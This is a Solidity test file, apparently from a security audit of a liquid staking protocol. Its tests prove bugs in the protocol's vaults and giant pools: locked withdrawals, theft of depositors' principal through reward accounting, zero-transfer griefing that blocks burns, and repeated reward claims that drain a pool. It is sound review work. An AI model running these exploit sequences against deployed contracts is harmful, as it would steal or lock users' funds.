pragma solidity ^0.8.13;

// SPDX-License-Identifier: MIT

import { TestUtils, MockAccountManager, MockLSDNFactory, MockLiquidStakingManager } from "../utils/TestUtils.sol";
import { GiantMevAndFeesPool } from "../../contracts/liquid-staking/GiantMevAndFeesPool.sol";
import { GiantSavETHVaultPool } from "../../contracts/liquid-staking/GiantSavETHVaultPool.sol";
import { StakingFundsVault } from "../../contracts/liquid-staking/StakingFundsVault.sol";
import { SavETHVault } from "../../contracts/liquid-staking/SavETHVault.sol";
import { LPToken } from "../../contracts/liquid-staking/LPToken.sol";
import { LSDNFactory } from "../../contracts/liquid-staking/LSDNFactory.sol";
import { MockSavETHVault } from "../../contracts/testing/liquid-staking/MockSavETHVault.sol";
import { MockStakingFundsVault } from "../../contracts/testing/liquid-staking/MockStakingFundsVault.sol";

/// Reviewer C (state over time) proofs. Each test PASSES while the bug exists.
contract ReviewCTest is TestUtils {

    StakingFundsVault sfv;
    address attacker = address(0xA77A);
    address alice = address(0xA11CE);
    address bob = address(0xB0B);

    function setUp() public {
        vm.startPrank(accountFive);
        factory = createMockLSDNFactory();
        vm.stopPrank();
        manager = deployNewLiquidStakingNetwork(factory, admin, false, "LSDN");
        savETHVault = MockSavETHVault(address(manager.savETHVault()));
        stakingFundsVault = MockStakingFundsVault(payable(address(manager.stakingFundsVault())));
        sfv = StakingFundsVault(payable(address(stakingFundsVault)));
    }

    function _fundAndDeposit(address user, bytes memory key, uint256 sav, uint256 sf) internal {
        vm.deal(user, sav + sf);
        if (sav > 0) depositIntoDefaultSavETHVault(user, key, sav);
        if (sf > 0) depositIntoDefaultStakingFundsVault(user, key, sf);
    }

    // ---------------------------------------------------------------------------------------------
    // C-01: GiantMevAndFeesPool giant LP can never be burnt -> withdrawETH / withdrawLPTokens always revert
    // ---------------------------------------------------------------------------------------------
    function test_C01_giantMevLPCannotBeBurnt_withdrawETHAlwaysReverts() public {
        GiantMevAndFeesPool pool = new GiantMevAndFeesPool(LSDNFactory(address(factory)));
        vm.deal(alice, 1 ether);
        vm.prank(alice);
        pool.depositETH{value: 1 ether}(1 ether);
        assertEq(pool.idleETH(), 1 ether);

        vm.warp(block.timestamp + 30 days);

        // ETH is idle, alice holds the LP, yet withdrawal is impossible forever
        vm.prank(alice);
        vm.expectRevert(bytes("Zero address"));
        pool.withdrawETH(1 ether);

        assertEq(address(pool).balance, 1 ether);
        assertEq(alice.balance, 0);
    }

    // ---------------------------------------------------------------------------------------------
    // C-02: once a knot has minted derivatives, a later LP deposit for another knot is booked as
    // reward and can be claimed by the minted knot's LPs (theft); the vault cannot then stake.
    // ---------------------------------------------------------------------------------------------
    function test_C02_depositAfterFirstMintIsDistributedAsRewards() public {
        address lp1 = accountTwo;
        vm.deal(lp1, 4 ether);
        vm.deal(accountThree, 24 ether);
        depositStakeAndMintDerivativesForDefaultNetwork(accountOne, lp1, accountThree, blsPubKeyOne);
        assertEq(sfv.totalShares(), 4 ether);
        assertEq(address(sfv).balance, 0);

        // second knot registered; victim funds its staking-funds share
        registerSingleBLSPubKey(accountOne, blsPubKeyTwo, accountFour);
        _fundAndDeposit(alice, blsPubKeyTwo, 0, 4 ether);
        assertEq(address(sfv).balance, 4 ether);

        // lp1 (holder for knot one) claims "rewards" - receives alice's principal
        vm.warp(block.timestamp + 1 hours);
        vm.prank(lp1);
        sfv.claimRewards(lp1, getBytesArrayFromBytes(blsPubKeyOne));
        assertEq(lp1.balance, 4 ether, "lp1 took the victim deposit");
        assertEq(address(sfv).balance, 0);

        // victim can neither get the ETH back nor get the knot staked
        LPToken lpTwo = sfv.lpTokenForKnot(blsPubKeyTwo);
        vm.prank(alice);
        vm.expectRevert(bytes("Transfer failed"));
        sfv.burnLPForETH(lpTwo, 4 ether);
    }

    // Same root cause, no claim: once the knot is staked the vault's balance falls below totalETHSeen
    // and every updateAccumulatedETHPerLP() underflows -> deposits, burns, claims and transfers all revert.
    function test_C02b_stakeAfterDepositBricksVault() public {
        vm.deal(accountTwo, 4 ether);
        vm.deal(accountThree, 24 ether);
        depositStakeAndMintDerivativesForDefaultNetwork(accountOne, accountTwo, accountThree, blsPubKeyOne);

        registerSingleBLSPubKey(accountOne, blsPubKeyTwo, accountFour);
        _fundAndDeposit(alice, blsPubKeyTwo, 24 ether, 4 ether);
        assertEq(sfv.totalETHSeen(), 4 ether);
        stakeSingleBlsPubKey(blsPubKeyTwo);
        assertEq(address(sfv).balance, 0);

        vm.expectRevert(); // arithmetic underflow in received - totalETHSeen
        sfv.updateAccumulatedETHPerLP();

        vm.warp(block.timestamp + 1 hours);
        vm.prank(accountTwo);
        vm.expectRevert();
        sfv.claimRewards(accountTwo, getBytesArrayFromBytes(blsPubKeyOne));
    }

    // ---------------------------------------------------------------------------------------------
    // C-03: LPs of a knot that mints later receive rewards accrued before their knot minted
    // (claimed snapshot is taken at deposit, totalShares grows at mint without a checkpoint).
    // ---------------------------------------------------------------------------------------------
    function test_C03_laterMintedKnotLPsTakeEarlierRewards() public {
        address lp1 = accountTwo;
        address lp2 = alice;
        registerSingleBLSPubKey(accountOne, blsPubKeyOne, accountFour);
        registerSingleBLSPubKey(accountOne, blsPubKeyTwo, accountFour);
        _fundAndDeposit(accountThree, blsPubKeyOne, 24 ether, 0);
        _fundAndDeposit(accountThree, blsPubKeyTwo, 24 ether, 0);
        _fundAndDeposit(lp1, blsPubKeyOne, 0, 4 ether);
        _fundAndDeposit(lp2, blsPubKeyTwo, 0, 4 ether);

        // both knots staked, only knot one has minted derivatives
        stakeAndMintDerivativesSingleKey(blsPubKeyOne);
        stakeSingleBlsPubKey(blsPubKeyTwo);
        MockAccountManager(factory.accountMan()).setLifecycleStatus(blsPubKeyTwo, 2);
        assertEq(address(sfv).balance, 0);

        // 2 ETH of fees to the syndicate: 1 ETH belongs to the vault, earned only by knot one shares
        vm.deal(address(this), 2 ether);
        sendEIP1559RewardsToSyndicateAtAddress(2 ether, manager.syndicate());
        sfv.claimFundsFromSyndicateForDistribution(getBytesArrayFromBytes(blsPubKeyOne));
        uint256 earnedByKnotOne = address(sfv).balance;
        assertGt(earnedByKnotOne, 0.99 ether);

        // knot two mints afterwards
        mintDerivativesSingleBlsPubKey(blsPubKeyTwo);
        MockAccountManager(factory.accountMan()).setLifecycleStatus(blsPubKeyTwo, 3);

        vm.warp(block.timestamp + 1 hours);
        vm.prank(lp2);
        sfv.claimRewards(lp2, getBytesArrayFromBytes(blsPubKeyTwo));
        // lp2 got everything knot one earned before knot two existed
        assertEq(lp2.balance, earnedByKnotOne);

        // lp1, the only one who earned it, gets nothing
        vm.prank(lp1);
        vm.expectRevert(bytes("Failed to transfer"));
        sfv.claimRewards(lp1, getBytesArrayFromBytes(blsPubKeyOne));
    }

    // ---------------------------------------------------------------------------------------------
    // C-04: zero-amount LP transfer from anyone resets the victim's lastInteractedTimestamp,
    // blocking burns / withdrawals indefinitely.
    // ---------------------------------------------------------------------------------------------
    function test_C04_zeroTransferResetsFreshnessAndBlocksBurn() public {
        registerSingleBLSPubKey(accountOne, blsPubKeyOne, accountFour);
        _fundAndDeposit(alice, blsPubKeyOne, 24 ether, 4 ether);
        LPToken savLP = savETHVault.lpTokenForKnot(blsPubKeyOne);
        LPToken sfLP = sfv.lpTokenForKnot(blsPubKeyOne);

        vm.warp(block.timestamp + 1 days);

        // attacker holds nothing and pays only gas
        vm.startPrank(attacker);
        savLP.transfer(alice, 0);
        sfLP.transfer(alice, 0);
        vm.stopPrank();

        vm.startPrank(alice);
        vm.expectRevert(bytes("Liquidity is still fresh"));
        savETHVault.burnLPToken(savLP, 24 ether);
        vm.expectRevert(bytes("Too new"));
        sfv.burnLPForETH(sfLP, 4 ether);
        vm.stopPrank();
    }

    function test_C04b_zeroTransferBlocksGiantSavETHWithdrawLP() public {
        GiantSavETHVaultPool pool = new GiantSavETHVaultPool(LSDNFactory(address(factory)));
        registerSingleBLSPubKey(accountOne, blsPubKeyOne, accountFour);
        vm.deal(alice, 24 ether);
        vm.prank(alice);
        pool.depositETH{value: 24 ether}(24 ether);

        bytes[][] memory keys = new bytes[][](1);
        keys[0] = getBytesArrayFromBytes(blsPubKeyOne);
        uint256[][] memory amts = new uint256[][](1);
        amts[0] = getUint256ArrayFromValues(24 ether);
        pool.batchDepositETHForStaking(getAddressArrayFromValues(address(savETHVault)), getUint256ArrayFromValues(24 ether), keys, amts);

        vm.warp(block.timestamp + 2 days);
        vm.prank(attacker);
        pool.lpTokenETH().transfer(alice, 0);

        LPToken[] memory toks = new LPToken[](1);
        toks[0] = savETHVault.lpTokenForKnot(blsPubKeyOne);
        vm.prank(alice);
        vm.expectRevert(bytes("Too new"));
        pool.withdrawLPTokens(toks, getUint256ArrayFromValues(24 ether));
    }

    // ---------------------------------------------------------------------------------------------
    // C-05: DAO can never whitelist a node runner -> once whitelisting is on, no registrations possible
    // ---------------------------------------------------------------------------------------------
    function test_C05_whitelistStatusUpdateAlwaysReverts() public {
        vm.startPrank(manager.dao());
        vm.expectRevert(bytes("Unnecessary update to same status"));
        manager.updateNodeRunnerWhitelistStatus(accountOne, true);
        manager.updateWhitelisting(true);
        vm.stopPrank();

        vm.deal(accountOne, 4 ether);
        vm.prank(accountOne);
        vm.expectRevert(bytes("Invalid node runner"));
        manager.registerBLSPublicKeys{value: 4 ether}(
            getBytesArrayFromBytes(blsPubKeyOne), getBytesArrayFromBytes(blsPubKeyOne), accountFour
        );
    }

    // ---------------------------------------------------------------------------------------------
    // C-06: GiantSavETHVaultPool cannot receive ETH -> unused ETH can never be brought back
    // ---------------------------------------------------------------------------------------------
    function test_C06_giantSavETHCannotBringBackUnusedETH() public {
        GiantSavETHVaultPool pool = new GiantSavETHVaultPool(LSDNFactory(address(factory)));
        registerSingleBLSPubKey(accountOne, blsPubKeyOne, accountFour);
        vm.deal(alice, 24 ether);
        vm.prank(alice);
        pool.depositETH{value: 24 ether}(24 ether);

        bytes[][] memory keys = new bytes[][](1);
        keys[0] = getBytesArrayFromBytes(blsPubKeyOne);
        uint256[][] memory amts = new uint256[][](1);
        amts[0] = getUint256ArrayFromValues(24 ether);
        pool.batchDepositETHForStaking(getAddressArrayFromValues(address(savETHVault)), getUint256ArrayFromValues(24 ether), keys, amts);

        // node runner walks away: key never staked
        vm.warp(block.timestamp + 2 days);
        LPToken[][] memory toks = new LPToken[][](1);
        toks[0] = new LPToken[](1);
        toks[0][0] = savETHVault.lpTokenForKnot(blsPubKeyOne);
        vm.expectRevert(bytes("Transfer failed"));
        pool.bringUnusedETHBackIntoGiantPool(getAddressArrayFromValues(address(savETHVault)), toks, amts);
        assertEq(address(savETHVault).balance, 24 ether);
        assertEq(pool.idleETH(), 0);
    }

    // ---------------------------------------------------------------------------------------------
    // C-07: GiantMevAndFeesPool.bringUnusedETHBackIntoGiantPool does not restore idleETH, so the
    // returned principal is booked as rewards and paid to every giant LP holder
    // ---------------------------------------------------------------------------------------------
    function test_C07_returnedPrincipalPaidOutAsRewards() public {
        GiantMevAndFeesPool pool = new GiantMevAndFeesPool(LSDNFactory(address(factory)));
        registerSingleBLSPubKey(accountOne, blsPubKeyOne, accountFour);

        vm.deal(alice, 4 ether);
        vm.prank(alice);
        pool.depositETH{value: 4 ether}(4 ether);

        bytes[][] memory keys = new bytes[][](1);
        keys[0] = getBytesArrayFromBytes(blsPubKeyOne);
        uint256[][] memory amts = new uint256[][](1);
        amts[0] = getUint256ArrayFromValues(4 ether);
        pool.batchDepositETHForStaking(getAddressArrayFromValues(address(sfv)), getUint256ArrayFromValues(4 ether), keys, amts);

        // bob joins later with idle ETH
        vm.deal(bob, 4 ether);
        vm.prank(bob);
        pool.depositETH{value: 4 ether}(4 ether);

        // key never staked; anyone brings alice's principal back
        vm.warp(block.timestamp + 1 hours);
        LPToken[][] memory toks = new LPToken[][](1);
        toks[0] = new LPToken[](1);
        toks[0][0] = sfv.lpTokenForKnot(blsPubKeyOne);
        pool.bringUnusedETHBackIntoGiantPool(getAddressArrayFromValues(address(sfv)), toks, amts);
        assertEq(address(pool).balance, 8 ether);
        assertEq(pool.idleETH(), 4 ether, "idleETH not restored");
        assertEq(pool.totalRewardsReceived(), 4 ether, "principal counted as rewards");

        bytes[][] memory none = new bytes[][](1);
        none[0] = new bytes[](0);
        vm.prank(bob);
        pool.claimRewards(bob, getAddressArrayFromValues(address(sfv)), none);
        assertEq(bob.balance, 2 ether, "bob took half of alice's principal");
    }

    // ---------------------------------------------------------------------------------------------
    // C-08: rotateLPTokens caps the new token at 24 ether even in the staking funds vault (max 4):
    // anyone can push a knot's SFV LP supply above 4 ether, making stake() impossible
    // ---------------------------------------------------------------------------------------------
    function test_C08_rotateOverfillsStakingFundsKnotBlockingStake() public {
        registerSingleBLSPubKey(accountOne, blsPubKeyOne, accountFour);
        registerSingleBLSPubKey(accountOne, blsPubKeyTwo, accountFour);
        _fundAndDeposit(alice, blsPubKeyTwo, 24 ether, 4 ether);      // knot two fully funded
        _fundAndDeposit(attacker, blsPubKeyOne, 0, 1 ether);           // attacker LP in knot one

        vm.warp(block.timestamp + 1 hours);
        LPToken lp1 = sfv.lpTokenForKnot(blsPubKeyOne);
        LPToken lp2 = sfv.lpTokenForKnot(blsPubKeyTwo);
        vm.prank(attacker);
        sfv.rotateLPTokens(lp1, lp2, 0.001 ether);
        assertEq(lp2.totalSupply(), 4.001 ether);
        assertGt(lp2.totalSupply(), sfv.maxStakingAmountPerValidator());

        vm.expectRevert(bytes("DAO staking funds vault balance must be at least 4 ether"));
        stakeSingleBlsPubKey(blsPubKeyTwo);
    }

    // ---------------------------------------------------------------------------------------------
    // C-09: _distributeETHRewardsToUserForToken stores `claimed = due` instead of `claimed += due`,
    // so a holder with a non-zero claim checkpoint can claim the same amount again and again
    // ---------------------------------------------------------------------------------------------
    function test_C09_repeatedClaimsDrainGiantMevPool() public {
        GiantMevAndFeesPool pool = new GiantMevAndFeesPool(LSDNFactory(address(factory)));
        bytes[][] memory none = new bytes[][](1);
        none[0] = new bytes[](0);
        address[] memory vaults = getAddressArrayFromValues(address(sfv));

        vm.deal(alice, 1 ether);
        vm.prank(alice);
        pool.depositETH{value: 1 ether}(1 ether);

        vm.deal(address(this), 3 ether);
        (bool ok,) = address(pool).call{value: 1 ether}("");
        assertTrue(ok);
        pool.updateAccumulatedETHPerLP();

        vm.deal(bob, 1 ether);
        vm.prank(bob);
        pool.depositETH{value: 1 ether}(1 ether);   // claimed[bob] = 1 ether checkpoint

        (ok,) = address(pool).call{value: 2 ether}("");
        assertTrue(ok);

        // bob is owed 1 ether; he claims it three times
        vm.startPrank(bob);
        pool.claimRewards(bob, vaults, none);
        pool.claimRewards(bob, vaults, none);
        pool.claimRewards(bob, vaults, none);
        vm.stopPrank();
        assertEq(bob.balance, 3 ether, "bob claimed 3x his 1 ether entitlement");
        // what is left cannot cover idle principal (2 ether) plus alice's 2 ether of rewards
        assertLt(address(pool).balance, pool.idleETH() + 2 ether);
    }
}
